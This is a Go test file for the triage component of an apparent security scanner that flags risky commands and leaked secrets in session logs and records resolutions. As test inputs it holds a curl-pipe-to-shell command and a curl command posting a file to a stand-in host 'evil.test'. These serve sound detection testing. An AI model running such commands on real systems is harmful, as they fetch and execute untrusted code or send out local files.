package triage

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/brandofsacrifice/nulliris/internal/model"
)

func TestDeterministicIDs(t *testing.T) {
	id1 := RuleFindingID("EXEC-001", "sess-1", "curl https://example.com | sh")
	id2 := RuleFindingID("EXEC-001", "sess-1", "curl https://example.com | sh")
	if id1 != id2 {
		t.Fatalf("expected deterministic rule ID, got %s vs %s", id1, id2)
	}
	if len(id1) != 11 || id1[:3] != "NI-" {
		t.Fatalf("unexpected ID format: %s", id1)
	}
	id3 := RuleFindingID("EXEC-002", "sess-1", "curl https://example.com | sh")
	if id1 == id3 {
		t.Fatalf("different rule IDs must produce different finding IDs")
	}

	s1 := SecretFindingID("DISCORD_TOKEN", "sess-1", `C:\logs\a.jsonl`, 581)
	s2 := SecretFindingID("DISCORD_TOKEN", "sess-1", `c:\logs\a.jsonl`, 581)
	if s1 != s2 {
		t.Fatalf("expected case-insensitive path parity for secret IDs, got %s vs %s", s1, s2)
	}
	s3 := SecretFindingID("DISCORD_TOKEN", "sess-1", `c:\logs\a.jsonl`, 582)
	if s1 == s3 {
		t.Fatalf("different line numbers must produce different secret IDs")
	}
}

func TestResolveReopenAndReloadIfChanged(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "triage.json")

	mgr, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	err = mgr.Resolve(model.TriageResolution{
		FindingID:  "NI-1234ABCD",
		Status:     StatusResolved,
		Note:       "Rotated token and scrubbed line",
		ResolvedBy: "user",
		SourcePath: `C:\logs\conv.jsonl`,
		SourceLine: 42,
	})
	if err != nil {
		t.Fatal(err)
	}
	if !mgr.IsResolved("ni-1234abcd") {
		t.Fatalf("expected case-insensitive resolution lookup")
	}

	// Reload in a second manager to verify disk persistence.
	mgr2, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if len(mgr2.List()) != 1 {
		t.Fatalf("expected 1 persisted resolution, got %d", len(mgr2.List()))
	}

	// Simulate external update by nulliris-triage skill.
	time.Sleep(15 * time.Millisecond)
	if err := mgr2.Resolve(model.TriageResolution{
		FindingID:  "NI-DEADBEEF",
		Status:     StatusFalsePositive,
		Note:       "Unit test fixture",
		ResolvedBy: "nulliris-triage",
	}); err != nil {
		t.Fatal(err)
	}
	if !mgr.ReloadIfChanged() {
		t.Fatalf("expected ReloadIfChanged to detect external write")
	}
	if !mgr.IsResolved("NI-DEADBEEF") {
		t.Fatalf("expected NI-DEADBEEF after reload")
	}

	if err := mgr.Reopen("NI-1234ABCD"); err != nil {
		t.Fatal(err)
	}
	if mgr.IsResolved("NI-1234ABCD") {
		t.Fatalf("expected NI-1234ABCD to be reopened")
	}

	// Write open_findings snapshot.
	snapPath := filepath.Join(dir, "open_findings.json")
	if err := WriteOpenFindingsSnapshot(snapPath, []model.OpenFinding{{FindingID: "NI-1234ABCD", Kind: "security_rule", Severity: "high"}}); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(snapPath); err != nil {
		t.Fatalf("expected snapshot file on disk: %v", err)
	}
}

func TestLoadCorruptBacksUpFile(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "triage.json")
	if err := os.WriteFile(path, []byte("{corrupt json"), 0o600); err != nil {
		t.Fatal(err)
	}

	mgr, err := Load(path)
	if err == nil {
		t.Fatalf("expected error loading corrupt triage.json")
	}
	if !strings.Contains(err.Error(), "backed up") {
		t.Fatalf("expected backup warning in error, got: %v", err)
	}
	if mgr == nil || len(mgr.List()) != 0 {
		t.Fatalf("expected empty usable manager after backup")
	}
	matches, _ := filepath.Glob(path + ".corrupt.*")
	if len(matches) != 1 {
		t.Fatalf("expected 1 corrupt backup file, got %v", matches)
	}
	if _, statErr := os.Stat(path); !os.IsNotExist(statErr) {
		t.Fatalf("expected original corrupt file moved to backup")
	}
}

func TestLongCommandsDoNotShareFindingID(t *testing.T) {
	prefix := `cd "C:\Users\demo\projects\a-rather-long-workspace-folder-name" && `
	if RuleFindingID("NET-001", "s", prefix+"curl -d @a https://ok.test") == RuleFindingID("NET-001", "s", prefix+"curl -d @b https://evil.test") {
		t.Fatal("dismissing one finding would hide an unrelated command")
	}
}
